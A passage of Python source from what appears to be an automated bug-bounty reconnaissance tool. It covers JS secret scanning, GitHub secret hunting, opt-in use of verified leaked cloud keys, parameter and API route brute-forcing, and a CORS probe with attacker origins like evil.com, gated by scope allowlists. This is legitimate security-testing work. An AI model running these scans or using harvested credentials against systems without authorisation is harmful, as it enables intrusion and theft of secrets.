        _mark_degraded("secretfinder", f"could not invalidate stale output: {exc}")

    # Prefer the JS list recon already produced (recon.sh populates
    # urls/js_files.txt from katana/wayback). Fall back to greping
    # live/urls.txt only if that's missing — live/urls.txt typically
    # contains base hosts only, not crawled paths, so the grep yields
    # nothing and used to abort this phase with [FAIL].
    js_urls_file = os.path.join(js_dir, "js_urls.txt")
    recon_js_file = os.path.join(recon_dir, "urls", "js_files.txt")
    urls_file = os.path.join(recon_dir, "live", "urls.txt")

    source_file = ""
    filter_js = False
    if _file_nonempty(recon_js_file):
        source_file = recon_js_file
    elif os.path.isfile(urls_file):
        source_file = urls_file
        filter_js = True
    if not source_file:
        log("warn", f"No urls source for {domain} — run recon first")
        _brain_phase_complete("JS ANALYSIS", False, detail=f"target={domain} missing urls source")
        return False

    try:
        with open(source_file, encoding="utf-8", errors="replace") as handle:
            raw_js_lines = handle.readlines()
        selected_urls, rejected_js_urls, _raw_unique = select_js_analysis_urls(
            raw_js_lines, require_js_suffix=filter_js,
        )
        _atomic_write_text(
            js_urls_file,
            "\n".join(selected_urls) + ("\n" if selected_urls else ""),
        )
    except OSError as exc:
        log("err", f"Could not build JS URL corpus: {exc}")
        _mark_degraded("js_download", f"could not build URL corpus: {exc}")
        _brain_phase_complete("JS ANALYSIS", False, detail=f"target={domain} URL corpus error")
        return False

    if not selected_urls:
        log("warn", "No JS files found in URLs")
        _brain_phase_complete("JS ANALYSIS", False, detail=f"target={domain} no JS URLs found")
        return False

    js_count = len(selected_urls)
    log("info", f"Found {js_count} JS files — analyzing...")

    # P1 — bound the serial per-URL curl loops (jsluice/SecretFinder) to a top-N
    # subset. On a large estate (5590 JS URLs) the uncapped loops blew the phase
    # watchdog (1200s/300s SIGKILL, ~15% scanned) and reported partial coverage.
    # Cap keeps the phase bounded; JS_ANALYSIS_MAX_URLS=0 restores "scan all".
    _js_max = int(os.environ.get("JS_ANALYSIS_MAX_URLS", "800"))
    js_scan_file = js_urls_file
    if _js_max > 0 and js_count > _js_max:
        js_scan_file = os.path.join(js_dir, "js_urls_scan.txt")
        _atomic_write_text(js_scan_file, "\n".join(selected_urls[:_js_max]) + "\n")
        log("warn", f"JS analysis capped at {_js_max} of {js_count} valid JS URLs "
                    f"(rejected {rejected_js_urls} junk URL(s); "
                    f"JS_ANALYSIS_MAX_URLS=0 for all) — partial coverage")
        _mark_degraded(
            "js_analysis",
            f"URL surface capped: analyzed {_js_max} of {js_count} valid JS URLs "
            f"(rejected {rejected_js_urls} non-absolute/concatenated/semicolon/multi-scheme URL(s) before the cap)",
        )
    elif rejected_js_urls:
        log("warn", f"Rejected {rejected_js_urls} junk JS URL(s) before analysis")
        _mark_degraded(
            "js_analysis",
            f"rejected {rejected_js_urls} non-absolute/concatenated/semicolon/multi-scheme URL(s) before analysis",
        )

    jsluice_bin  = _tool_bin("jsluice")
    secretfinder = _tool_bin("secretfinder")
    trufflehog   = _tool_bin("trufflehog")

    dl_dir = os.path.join(js_dir, "downloaded")
    try:
        requested, reported_downloads = _download_js_corpus(js_scan_file, dl_dir)
    except Exception as exc:
        _mark_degraded("js_download", f"corpus download failed: {type(exc).__name__}: {exc}")
        _brain_phase_complete("JS ANALYSIS", False, detail=f"target={domain} download failure")
        return False
    manifest = os.path.join(dl_dir, "manifest.tsv")
    current_files = _current_js_manifest_files(dl_dir)
    downloaded = len(current_files)
    log("info", f"JS corpus fetched once: {downloaded}/{requested} bundle(s) "
                f"with provenance manifest -> {manifest}")
    if reported_downloads != downloaded:
        _mark_degraded(
            "js_download",
            f"manifest/download count mismatch: reported={reported_downloads} verified={downloaded}",
        )
    if downloaded == 0:
        reason = _js_download_failure_summary(dl_dir, requested, downloaded)
        log("warn", f"JS download degraded: {reason}")
        _mark_degraded("js_download", reason)
        try:
            _set_secretfinder_status(js_dir, valid=False, reason=reason)
        except OSError:
            pass
        _brain_phase_complete(
            "JS ANALYSIS",
            False,
            detail=f"target={domain} requested={requested} downloaded=0",
            artifacts={"js_manifest": manifest},
        )
        return False
    if requested and downloaded < requested:
        partial = _js_download_failure_summary(dl_dir, requested, downloaded)
        log("warn", f"JS download partial: {partial}")
        _mark_degraded("js_download", partial)
    local_jobs = max(1, min(int(os.environ.get("JS_LOCAL_WORKERS", "8")), 16))
    dynamic_timeout = max(JS_SCAN_TIMEOUT, min(7200, max(requested, 1) * 3))

    # ── jsluice: endpoints + secrets ──
    # v9.23 — the installed BishopFox jsluice has NO --input-format flag; raw stdin
    # is -j/--raw-input. The old `secrets --input-format=js` made jsluice print
    # "unknown flag: --input-format" to STDOUT (not stderr, so 2>/dev/null did not
    # hide it); tee captured those error lines and the counter reported them as
    # "secrets" (e.g. "5 secrets found" = 5 error lines). Pass proven files as
    # argv, de-duplicate in Python, and count only valid JSON objects.
    if _which(jsluice_bin):
        secrets_ok, secrets_detail = _run_jsluice_files(
            jsluice_bin, "secrets", current_files, jsluice_out,
            workers=local_jobs, timeout=dynamic_timeout,
        )
        urls_ok, urls_detail = _run_jsluice_files(
            jsluice_bin, "urls", current_files, endpoints_out,
            workers=local_jobs, timeout=dynamic_timeout,
        )
        if not secrets_ok or not urls_ok:
            detail = "; ".join(item for item in (secrets_detail, urls_detail) if item)
            _mark_degraded("jsluice", f"local analyzer failed: {detail or 'unknown error'}")
        if secrets_ok:
            count = _count_json_findings(jsluice_out)
            log("ok", f"jsluice: {count} secret(s) found → {jsluice_out}")
    else:
        log("warn", "jsluice not found — skipping")

    # ── SecretFinder ──
    # v9.23 — SecretFinder -o cli prints a "[ + ] URL: <url>" banner for EVERY
    # scanned URL even with zero matches; real matches are printed on their own
    # lines using a tab->tab separator. The old counter counted every non-blank
    # line, so N URLs => "N hits". Count only the separator lines, and mark them
    # unverified (most raw regex matches are noise: CSS, GUIDs, asset URLs).
    sf_exists = os.path.isfile(secretfinder)
    sf_dependencies_ok, sf_dependency_error = (
        _secretfinder_dependency_check() if sf_exists else (False, "")
    )
    if sf_exists and sf_dependencies_ok:
        sf_file_timeout = max(
            5,
            min(int(os.environ.get("SECRETFINDER_FILE_TIMEOUT", "60")), 300),
        )
        sf_successes, sf_failures, sf_detail = _run_secretfinder_files(
            secretfinder, current_files, sf_out,
            workers=local_jobs, timeout=sf_file_timeout,
        )
        if sf_successes:
            try:
                _set_secretfinder_status(
                    js_dir,
                    valid=True,
                    reason=("partial current run" if sf_failures else "current run complete"),
                    manifest=manifest,
                    output=sf_out,
                )
            except OSError as exc:
                _mark_degraded("secretfinder", f"could not publish provenance: {exc}")
            count = 0
            with open(sf_out, errors="ignore") as handle:
                count = sum(1 for line in handle if "\t->\t" in line)
            log("ok", f"SecretFinder: {count} raw match(es) [unverified] → {sf_out}")
        if sf_failures:
            _mark_degraded("secretfinder", sf_detail)
        if not sf_successes:
            reason = sf_detail or "no SecretFinder file scan completed"
            try:
                _set_secretfinder_status(js_dir, valid=False, reason=reason)
            except OSError:
                pass
    elif sf_exists:
        log("warn", "SecretFinder dependencies are unavailable in the active Python runtime")
        reason = f"dependency preflight failed: {sf_dependency_error or 'unknown import error'}"
        _mark_degraded(
            "secretfinder",
            reason,
        )
        try:
            _set_secretfinder_status(js_dir, valid=False, reason=reason)
        except OSError:
            pass
    else:
        log("warn", "SecretFinder not found at ~/tools/SecretFinder/")
        try:
            _set_secretfinder_status(js_dir, valid=False, reason="SecretFinder not installed")
        except OSError:
            pass

    # ── trufflehog: scan fetched JS content ──
    if _which(trufflehog):
        ok, detail = _run_trufflehog_files(
            trufflehog, current_files, tf_out, timeout=SECRET_TIMEOUT,
        )
        if ok:
            hits = _count_json_findings(tf_out)
            log("ok", f"TruffleHog: {hits} secrets → {tf_out}")
        else:
            _mark_degraded("trufflehog", f"local analyzer failed: {detail}")
    else:
        log("warn", "trufflehog not found")

    _brain_phase_complete(
        "JS ANALYSIS",
        True,
        detail=f"target={domain} js_urls={js_count} downloaded={downloaded}",
        artifacts={"js": js_dir},
    )
    return True


# ── NEW: Secret Hunt ───────────────────────────────────────────────────────────
# Opt-in (--assess-creds): when the secret scan turns up a VERIFIED cloud credential, run a
# STRICTLY READ-ONLY blast-radius assessment on it (cred_blast_radius). Default off because
# auto-using a discovered 3rd-party key is engagement-scope-sensitive. Set from main().
ASSESS_CREDS = False


def run_secret_hunt(domain: str) -> bool:
    """
    TruffleHog on recon artifacts + GitHound on GitHub for the domain.
    """
    log("phase", f"SECRET HUNT: {domain}")
    recon_dir  = _resolve_recon_dir(domain)
    secret_dir = os.path.join(recon_dir, "secrets")
    os.makedirs(secret_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("SECRET HUNT", f"target={domain}")

    trufflehog = _tool_bin("trufflehog")
    git_hound  = _tool_bin("git-hound")
    command_failed = False
    attempted_engines = 0
    successful_engines = 0

    # TruffleHog on full recon dir
    if _which(trufflehog):
        attempted_engines += 1
        tf_out = os.path.join(secret_dir, "trufflehog_recon.json")
        ok, out = run_cmd(
            f'{trufflehog} filesystem "{recon_dir}" --json --no-update 2>/dev/null | tee "{tf_out}"',
            timeout=SECRET_TIMEOUT,
            watch_file=secret_dir,
            watch_phase="SECRET HUNT"
        )
        if not ok:
            command_failed = True
            _mark_degraded("trufflehog", "recon secret scan command failed; any output is partial")
        else:
            successful_engines += 1
        if os.path.exists(tf_out):
            hits = _count_json_findings(tf_out)
            level = "crit" if hits else "ok" if ok else "warn"
            qualifier = "" if ok else " (partial/failed scan)"
            log(level, f"TruffleHog recon scan: {hits} secrets{qualifier} → {tf_out}")
    else:
        log("warn", "trufflehog not in PATH")
        _mark_degraded("trufflehog", "binary unavailable; recon secret scan was not invoked")

    # GitHound: search GitHub for secrets related to domain
    if _which(git_hound) and not _githound_config_ready(_githound_config_candidates()):
        # v10.5.0 — git-hound v1.7.2 nil-pointer-crashes when it has no usable
        # credential (it scrapes github.com/login). Skip cleanly instead of
        # running it into a crash whose stack trace looks like "results".
        _mark_degraded("git-hound",
                       "config.yml missing or placeholder creds — GitHub secret scan SKIPPED")
        log("warn", "git-hound: no usable GitHub creds in config.yml — skipping (cannot invent tokens; provide ~/.githound/config.yml)")
    elif _which(git_hound):
        attempted_engines += 1
        gh_out = os.path.join(secret_dir, "githound.txt")
        # v9.24 — capture stderr too: GitHound prints "[!] config.yml was not
        # found." to stdout, but other auth/rate-limit errors land on stderr.
        ok, out = run_cmd(
            f'echo "{domain}" | {git_hound} --dig-files --dig-commits 2>&1 | tee "{gh_out}"',
            timeout=SECRET_TIMEOUT,
            watch_file=secret_dir,
            watch_phase="SECRET HUNT"
        )
        if not ok:
            command_failed = True
            _mark_degraded("git-hound", "GitHub secret scan command failed; any output is partial")
        if os.path.exists(gh_out):
            gh_text = _read_text(gh_out)
            # If GitHound emitted a config/auth error (e.g. missing config.yml),
            # the scan never authenticated — do NOT report "0 results clean".
            # Surface a clear degradation instead.
            if _githound_output_is_error(gh_text):
                _mark_degraded("git-hound",
                               "not configured (config.yml / GitHub creds missing) — GitHub secret scan SKIPPED")
            else:
                if ok:
                    successful_engines += 1
                # Count only actual match lines; GitHound prefixes informational
                # warnings with "[!]" which are not findings.
                count = sum(1 for line in gh_text.splitlines()
                            if line.strip() and not line.lstrip().startswith("[!]"))
                level = "crit" if count else "ok" if ok else "warn"
                qualifier = "" if ok else " (partial/failed scan)"
                log(level, f"GitHound: {count} results{qualifier} → {gh_out}")
    else:
        log("warn", "git-hound not in PATH — skipping GitHub scan")
        _mark_degraded("git-hound", "binary unavailable; GitHub secret scan was not invoked")

    # ── Discovered-credential reporting (ALWAYS) + blast-radius (opt-in: --assess-creds) ──
    # A TruffleHog-VERIFIED cloud credential is a confirmed critical exposure — report it to the
    # report ALWAYS (passive, no network), so a proven leaked key can never be silently dropped.
    # Only the ACTIVE read-only blast-radius enumeration (boto3) is gated on --assess-creds.
    try:
        import cred_blast_radius
        findings_dir = _resolve_findings_dir(domain, create=True)
        summary = cred_blast_radius.run(recon_dir, findings_dir, active=ASSESS_CREDS, log=log)
        if summary:
            mode = "blast-radius assessed" if ASSESS_CREDS else \
                   "reported (run --assess-creds for read-only blast-radius)"
            log("crit", f"Exposed credentials: {summary['creds_assessed']} verified key(s) {mode} "
                        f"→ {os.path.join(findings_dir, 'exposed_credentials')}")
    except Exception as e:
        log("warn", f"cred reporting failed: {e}")

    # Passive reporting of old/verified credential evidence above is useful,
    # but it does not establish that a secret-scanning engine ran this time.
    phase_ok = successful_engines > 0 and not command_failed
    if not attempted_engines:
        phase_manifest.record_phase(
            _resolve_findings_dir(domain, create=True), "SECRET HUNT",
            status=phase_manifest.PHASE_SKIPPED,
            artifact_counts={"attempted_engines": 0, "successful_engines": 0},
        )
    elif not successful_engines:
        # A process can exit zero while reporting an authentication/config
        # error. Record the semantic phase failure as well as its raw exit so
        # the dashboard cannot infer usable coverage from that exit alone.
        phase_manifest.record_phase(
            _resolve_findings_dir(domain, create=True), "SECRET HUNT",
            status=phase_manifest.PHASE_FAILED,
            artifact_counts={"attempted_engines": attempted_engines, "successful_engines": 0},
        )
    _brain_phase_complete(
        "SECRET HUNT",
        phase_ok,
        detail=(f"target={domain} attempted_engines={attempted_engines} "
                f"successful_engines={successful_engines}"),
        artifacts={"secrets": secret_dir},
    )
    return phase_ok


# ── NEW: Parameter Discovery ───────────────────────────────────────────────────
def run_param_discovery(domain: str) -> bool:
    """
    Arjun (GET/POST param discovery) + ParamSpider (historic URLs with params)
    on all live hosts.
    """
    log("phase", f"PARAM DISCOVERY: {domain}")
    recon_dir  = _resolve_recon_dir(domain)
    param_dir  = os.path.join(recon_dir, "params")
    scope_locked = os.path.exists(os.path.join(recon_dir, "scope", "allow.txt")) or bool(os.environ.get("SCOPE_ALLOW_FILE"))
    allowed_hosts = _exact_allowed_hosts(domain, recon_dir) if scope_locked else None
    os.makedirs(param_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("PARAM DISCOVERY", f"target={domain}")

    live_file = os.path.join(recon_dir, "live", "urls.txt")
    with_params_file = os.path.join(recon_dir, "urls", "with_params.txt")
    if not os.path.isfile(live_file) and not os.path.isfile(with_params_file):
        log("warn", "No live urls.txt or urls/with_params.txt — run recon first")
        _brain_phase_complete("PARAM DISCOVERY", False, detail=f"target={domain} missing URL sources")
        return False

    # ParamSpider: historic URLs with parameters from Wayback.
    # ParamSpider 2.x dropped the -o flag and always writes to ./results/<domain>.txt
    # relative to CWD. We run it inside param_dir, then normalize the output path.
    if _which("paramspider"):
        result_file = os.path.join(param_dir, "paramspider.txt")
        ok, out = run_cmd(
            f'paramspider -d "{domain}"',
            cwd=param_dir,
            timeout=PARAM_TIMEOUT,
            watch_file=param_dir,
            watch_phase="PARAM DISCOVERY"
        )
        produced = os.path.join(param_dir, "results", f"{domain}.txt")
        if os.path.exists(produced):
            try:
                shutil.move(produced, result_file)
            except OSError:
                pass

        if os.path.exists(result_file):
            count = sum(1 for _ in open(result_file) if _.strip())
            log("ok", f"ParamSpider: {count} parameterized URLs → {result_file}")
        else:
            log("warn", f"ParamSpider output not found at {result_file}")
    else:
        log("warn", "paramspider not in PATH")

    # Arjun: find hidden GET/POST parameters on top live URLs.
    # Even 8 URLs against the default 25k-param wordlist with --stable
    # exceeds PARAM_TIMEOUT (observed rc=-9 at 905s twice). We use the
    # bundled small.txt wordlist (~835 params) and drop --stable; arjun
    # scales linearly with wordlist size and --stable triples runtime.
    arjun_failed = False
    if _which("arjun"):
        top_urls_file = os.path.join(param_dir, "top_urls.txt")
        # Env-overridable cap (parity with CORS_MAX_URLS). Default 5 mitigates
        # the observed rc=-9 timeouts at 905s against the 25k wordlist; set
        # ARJUN_MAX_URLS=0 for unlimited.
        ARJUN_MAX_URLS = int(os.environ.get("ARJUN_MAX_URLS", "5"))
        # Count the full live-URL surface BEFORE capping so we can surface the
        # coverage loss via _mark_degraded (matching the CORS/sqlmap pattern).
        from discovery_feedback import normalize_url
        _arjun_all_live = []
        _arjun_seen = set()
        for source in (live_file, os.path.join(recon_dir, "urls", "discovered_html.txt"),
                       os.path.join(recon_dir, "urls", "api_endpoints.txt"), with_params_file):
            for url in _collect_urls_from_file(source, strip_query=True):
                key = normalize_url(url)
                if key is None or key in _arjun_seen:
                    continue
                if scope_locked and not _url_in_exact_allowed_hosts(url, allowed_hosts):
                    continue
                _arjun_seen.add(key)
                _arjun_all_live.append(url)
        _arjun_limit = ARJUN_MAX_URLS if ARJUN_MAX_URLS > 0 else None
        arjun_inputs = _arjun_all_live[:_arjun_limit]
        if ARJUN_MAX_URLS > 0 and len(_arjun_all_live) > ARJUN_MAX_URLS:
            _mark_degraded("arjun", f"URL surface capped: probed {ARJUN_MAX_URLS} of "
                                    f"{len(_arjun_all_live)} candidate URLs (set ARJUN_MAX_URLS=0 for unlimited)")

        if scope_locked:
            arjun_inputs = [url for url in arjun_inputs if _url_in_exact_allowed_hosts(url, allowed_hosts)]
        if arjun_inputs:
            with open(top_urls_file, "w") as fh:
                fh.write("\n".join(arjun_inputs) + "\n")
            arjun_out = os.path.join(param_dir, "arjun.json")
            # Let the executable resolve its own bundled wordlist. It may live
            # in pipx/uv rather than this interpreter's import environment.
            wl_flag = " -w small"
            redirect_flag = " --disable-redirects" if scope_locked else ""
            ok, out = run_cmd(
                f'arjun -i "{top_urls_file}" -oJ "{arjun_out}"{wl_flag}{redirect_flag} '
                f'-t 10 -T 10 2>/dev/null',
                timeout=PARAM_TIMEOUT,
                watch_file=param_dir,
                watch_phase="PARAM DISCOVERY"
            )
            arjun_failed = not ok
            if arjun_failed:
                _mark_degraded("arjun", "parameter discovery command failed or timed out; coverage incomplete")
                log("warn", "Arjun failed — retaining available partial output; parameter coverage incomplete")
            if os.path.exists(arjun_out):
                try:
                    data = json.load(open(arjun_out))
                    total = sum(len(v.get("params", [])) for v in data.values())
                    log("warn" if arjun_failed else "ok", f"Arjun: {total} hidden params found → {arjun_out}")
                except Exception:
                    log("warn" if arjun_failed else "ok", f"Arjun output → {arjun_out}")
        else:
            log("warn", "Arjun skipped — no candidate URLs available")
    else:
        log("warn", "arjun not in PATH")

    _brain_phase_complete(
        "PARAM DISCOVERY",
        not arjun_failed,
        detail=f"target={domain} arjun_failed={int(arjun_failed)}",
        artifacts={"params": param_dir},
    )
    return not arjun_failed


# ── Discovery handoff ─────────────────────────────────────────────────────────
def _api_pending_consumers(domain: str, session_id: str | None = None) -> set[str]:
    path = os.path.join(_resolve_recon_dir(domain, session_id=session_id), "api", "discovery_feedback.json")
    data = _load_json(path, {})
    pending = data.get("pending_consumers", []) if isinstance(data, dict) else []
    if not isinstance(pending, list):
        return set()
    return {phase for phase in pending if isinstance(phase, str)}.intersection(
        {"scan", "js_analysis", "param_discovery"})


def _consume_api_discovery(domain: str, phase: str) -> None:
    path = os.path.join(_resolve_recon_dir(domain), "api", "discovery_feedback.json")
    data = _load_json(path, {})
    if isinstance(data, dict) and phase in data.get("pending_consumers", []):
        data["pending_consumers"] = sorted(set(data["pending_consumers"]) - {phase})
        _write_json(path, data)


def _promote_api_discovery(domain: str, response_file: str, *, producer_ok: bool) -> dict:
    """Make fresh scoped discovery inputs available before dependent phases."""
    recon_dir = _resolve_recon_dir(domain)
    pending = _api_pending_consumers(domain)
    feedback = {"changed": False, "errors": [], "pending_consumers": sorted(pending)}
    if producer_ok and os.path.isfile(response_file):
        from discovery_feedback import merge_ferox_discoveries
        feedback = merge_ferox_discoveries(recon_dir, response_file, target=domain)
        if feedback.get("added_js_urls"):
            pending.add("js_analysis")
        if any(feedback.get(key) for key in (
                "added_html_urls", "added_parameter_urls", "added_api_urls")):
            pending.add("param_discovery")
        if feedback.get("added_parameter_urls") or feedback.get("added_api_urls"):
            pending.add("scan")
        for error in feedback.get("errors", []):
            _mark_degraded("api_discovery", error)
        if feedback.get("changed"):
            log("info", f"Discovery handoff: {len(feedback.get('added_urls', []))} new scoped URLs, "
                        f"{len(feedback.get('added_js_urls', []))} JS inputs")
    elif producer_ok:
        reason = "successful discovery command produced no response artifact"
        feedback["errors"].append(reason)
        _mark_degraded("api_discovery", reason)
    feedback["pending_consumers"] = sorted(pending)
    feedback["producer_ok"] = producer_ok
    _write_json(os.path.join(recon_dir, "api", "discovery_feedback.json"), feedback)
    return feedback


# ── NEW: API Fuzzing ───────────────────────────────────────────────────────────
def run_api_fuzz(domain: str) -> bool:
    """
    Kiterunner: brute-force API routes using OpenAPI/Swagger wordlists.
    Feroxbuster: recursive directory/endpoint discovery on live hosts.
    """
    log("phase", f"API FUZZ: {domain}")
    recon_dir = _resolve_recon_dir(domain)
    api_dir   = os.path.join(recon_dir, "api")
    os.makedirs(api_dir, exist_ok=True)
    api_specs_dir = os.path.join(recon_dir, "api_specs")
    if _brain and _brain.enabled:
        _brain.phase_start("API FUZZ", f"target={domain}")

    live_file = os.path.join(recon_dir, "live", "httpx_full.txt")
    if not os.path.isfile(live_file):
        log("warn", "No httpx_full.txt — run recon first")
        _brain_phase_complete("API FUZZ", False, detail=f"target={domain} missing httpx_full.txt")
        return False

    kiterunner = _tool_bin("kiterunner")
    feroxbuster = _tool_bin("feroxbuster")
    api_audit = os.path.join(SCRIPT_DIR, "api_audit.py")
    ferox_ok = False
    fb_out = os.path.join(api_dir, "feroxbuster.json")

    # Autoswagger-style schema discovery + low-noise unauth API audit
    if os.path.isfile(api_audit):
        log("info", "OpenAPI audit: discovering specs and probing public GET operations...")
        ok, out = run_cmd(
            f'python3 "{api_audit}" --recon-dir "{recon_dir}" --max-hosts 30 --max-ops 120',
            timeout=API_FUZZ_TIMEOUT,
            watch_file=api_specs_dir,
            watch_phase="API FUZZ"
        )
        if out.strip():
            print(out.strip())
        spec_urls = os.path.join(recon_dir, "api_specs", "spec_urls.txt")
        unauth_hits = os.path.join(recon_dir, "api_specs", "unauth_api_findings.txt")
        if os.path.exists(spec_urls):
            log("ok", f"OpenAPI specs: {sum(1 for _ in open(spec_urls) if _.strip())} → {spec_urls}")
        if os.path.exists(unauth_hits):
            hits = sum(1 for _ in open(unauth_hits) if _.strip())
            level = "crit" if hits else "ok"
            log(level, f"OpenAPI unauth API findings: {hits} → {unauth_hits}")
    else:
        log("warn", "api_audit.py not found — skipping schema-derived API audit")

    # Kiterunner API route brute-force
    if _which(kiterunner):
        # Resolve a usable .kite routes file before invoking — otherwise we
        # waste a process and surface a misleading "rc=1" END API FUZZ entry.
        kite_candidates = [
            os.path.join(WORDLIST_DIR, "routes-large.kite"),
            os.path.join(WORDLIST_DIR, "routes-small.kite"),
            os.path.join(SCRIPT_DIR, "routes-large.kite"),
            os.path.join(SCRIPT_DIR, "routes-small.kite"),
        ]
        kite_file = next((p for p in kite_candidates if os.path.isfile(p)), None)
        if kite_file:
            kr_out = os.path.join(api_dir, "kiterunner.txt")
            ok, out = run_cmd(
                f'{kiterunner} scan "https://{domain}" --output "{kr_out}" '
                f'--kite-file "{kite_file}"',
                timeout=API_FUZZ_TIMEOUT,
                watch_file=api_dir,
                watch_phase="API FUZZ"
            )
            if os.path.exists(kr_out):
                count = sum(1 for _ in open(kr_out) if _.strip())
                log("ok", f"Kiterunner: {count} API routes found → {kr_out}")
            else:
                log("warn", "Kiterunner produced no output")
        else:
            log("warn",
                "Kiterunner skipped: no .kite routes file found "
                f"(expected one of routes-large.kite / routes-small.kite under {WORDLIST_DIR})")
    else:
        log("warn", "kiterunner not in PATH")

    # Feroxbuster: recursive dir brute on primary domain
    if _which(feroxbuster):
        _quarantine_managed_file(fb_out, os.path.join(api_dir, "stale-evidence", str(time.time_ns())))
        wordlist   = os.path.join(WORDLIST_DIR, "api-endpoints.txt")
        if not os.path.isfile(wordlist):
            wordlist = os.path.join(WORDLIST_DIR, "common.txt")

        # For .gov.in / .gov / Asian government/enterprise targets,
        # append Wooyun historical vuln paths (JSP/PHP heavy, high hit-rate)
        extra_wl = ""
        tld = domain.split(".")[-1]
        sld = ".".join(domain.split(".")[-2:])
        if tld in ("in", "cn", "jp", "kr") or sld in ("gov.in", "nic.in", "gov.cn"):
            wooyun_dir = os.path.join(WORDLIST_DIR, "wooyun_dir.txt")
            wooyun_jsp = os.path.join(WORDLIST_DIR, "wooyun_jsp.txt")
            if os.path.isfile(wooyun_dir):
                # Merge Wooyun into a combined wordlist for this run
                merged = os.path.join(api_dir, "wordlist_merged.txt")
                run_cmd(
                    f'cat "{wordlist}" "{wooyun_dir}" "{wooyun_jsp}" 2>/dev/null '
                    f'| sort -u > "{merged}"',
                    timeout=15
                )
                if os.path.isfile(merged):
                    wordlist = merged
                    log("info", f"Feroxbuster: using Wooyun+standard wordlist for {tld} target")

        ok, out = run_cmd(
            f'{feroxbuster} -u "https://{domain}" -w "{wordlist}" '
            f'-o "{fb_out}" --json --silent --auto-tune -k '
            f'--filter-status 404,301,302 2>/dev/null',
            timeout=API_FUZZ_TIMEOUT,
            watch_file=api_dir,
            watch_phase="API FUZZ"
        )
        ferox_ok = ok
        if os.path.exists(fb_out):
            hits = sum(1 for line in open(fb_out) if '"status"' in line and '"404"' not in line)
            log("ok", f"Feroxbuster: {hits} endpoints → {fb_out}")
    else:
        log("warn", "feroxbuster not in PATH")

    _promote_api_discovery(domain, fb_out, producer_ok=ferox_ok)
    _brain_phase_complete(
        "API FUZZ",
        True,
        detail=f"target={domain}",
        artifacts={"api": api_dir, "api_specs": api_specs_dir},
    )
    return True


# ── NEW: CORS Check ────────────────────────────────────────────────────────────
def run_cors_check(domain: str) -> bool:
    """
    Test CORS misconfigurations on all live hosts:
    - Reflects arbitrary Origin with Access-Control-Allow-Credentials: true
    - Null origin
    - Subdomain origin
    """
    log("phase", f"CORS CHECK: {domain}")
    recon_dir = _resolve_recon_dir(domain)
    cors_dir  = os.path.join(recon_dir, "cors")
    os.makedirs(cors_dir, exist_ok=True)
    if _brain and _brain.enabled:
        _brain.phase_start("CORS CHECK", f"target={domain}")

    live_file = os.path.join(recon_dir, "live", "urls.txt")
    if not os.path.isfile(live_file):
        log("warn", "No urls.txt — run recon first")
        _brain_phase_complete("CORS CHECK", False, detail=f"target={domain} missing urls.txt")
        return False

    from scope_checker import _load_allow_file
    scope_file = os.environ.get("SCOPE_ALLOW_FILE") or os.path.join(recon_dir, "scope", "allow.txt")
    scope_locked = bool(os.environ.get("SCOPE_ALLOW_FILE")) or os.path.exists(scope_file) or os.environ.get("SCOPE_LOCK") == "1"
    if scope_locked and not _load_allow_file(scope_file):
        _mark_degraded("cors", "missing or empty exact-host CORS allowlist; no requests issued")
        _brain_phase_complete("CORS CHECK", False, detail=f"target={domain} invalid scope allowlist")
        return False

    cors_out = os.path.join(cors_dir, "cors_findings.txt")
    scope_coverage = os.path.join(cors_dir, "scope_coverage.json")
    # Test each live URL for CORS misconfig
    # audit-fix (finding 6): the old ``[:100]`` slice silently dropped every live
    # URL past the first 100 with no coverage marker. CORS_MAX_URLS (env
    # CORS_MAX_URLS, default 0 = unlimited) replaces it; when a positive cap drops
    # URLs we record a degradation below so the report shows partial coverage.
    cors_script = f"""
import json, sys, urllib.request
# Generated in the session directory, not alongside the scope helpers.
sys.path.insert(0, {SCRIPT_DIR!r})
scope_locked = {scope_locked!r}
scope_file = {scope_file!r}
if scope_locked:
    from scope_checker import _load_allow_file
    from scoped_http import get as scoped_get
_all_urls = open({live_file!r}).read().splitlines()
_cap = {CORS_MAX_URLS}
urls = _all_urls[:_cap] if _cap > 0 else _all_urls
findings = []
coverage = {{"tested": 0, "blocked": [], "errors": []}}
target_domain = {domain!r}
origins = [
    "https://evil.com",
    "null",
    f"https://evil.{{target_domain}}",
    f"https://{{target_domain}}.evil.com",
]
for url in urls:
    for origin in origins:
        try:
            headers = {{"Origin": origin, "User-Agent": "Mozilla/5.0"}}
            if scope_locked:
                # The live URL corpus is untrusted. Reload the authoritative
                # scope for EACH Origin request, and gate every redirect hop.
                resp = scoped_get(url, _load_allow_file(scope_file), timeout=5,
                                  headers=headers, max_body=0)
            else:
                req = urllib.request.Request(url, headers=headers)
                resp = urllib.request.urlopen(req, timeout=5)
            try:
                acao = resp.headers.get("Access-Control-Allow-Origin", "")
                acac = resp.headers.get("Access-Control-Allow-Credentials", "")
            finally:
                resp.close()
            coverage["tested"] += 1
            cred = acac.strip().lower() == "true"
            line = None
            if acao == origin:
                # Reflected attacker origin — always a real signal.
                sev = "HIGH" if cred else "MEDIUM"
                line = f"CORS-REFLECT | sev={{sev}} | {{url}} | Origin: {{origin}} → ACAO: {{acao}} | Creds: {{acac}}"
            elif acao == "*":
                if cred:
                    # ACAO:* + ACAC:true — browsers reject this combo, but flag it.
                    line = f"CORS-REFLECT | sev=MEDIUM | {{url}} | Origin: {{origin}} → ACAO: {{acao}} | Creds: {{acac}}"
                else:
                    # Wildcard without credentials is standard public behaviour,
                    # non-exploitable (browsers refuse creds with ACAO:*) — info only.
                    line = f"CORS-INFO | {{url}} | Origin: {{origin}} → ACAO: {{acao}} | Creds: {{acac}}"
            if line:
                findings.append(line)
                print(line, flush=True)
        except Exception as exc:
            if scope_locked:
                entry = {{"url": url, "origin": origin, "reason": str(exc)}}
                if hasattr(exc, "destination"):
                    entry.update(source=exc.source, destination=exc.destination)
                    coverage["blocked"].append(entry)
                else:
                    coverage["errors"].append(entry)
with open({cors_out!r}, "w") as f:
    f.write("\\n".join(findings))
if scope_locked:
    with open({scope_coverage!r}, "w") as f:
        json.dump(coverage, f, indent=2)
print(f"[CORS] {{len(findings)}} findings saved to " + {cors_out!r})
"""
    cors_script_path = os.path.join(cors_dir, "_cors_test.py")
    with open(cors_script_path, "w") as f:
        f.write(cors_script)

    ok, out = run_cmd(
        f'{shlex.quote(sys.executable)} {shlex.quote(cors_script_path)}',
        timeout=CORS_TIMEOUT,
        watch_file=cors_dir,
        watch_phase="CORS CHECK",
    )
    print(out.strip())

    cors_partial = False
    if scope_locked:
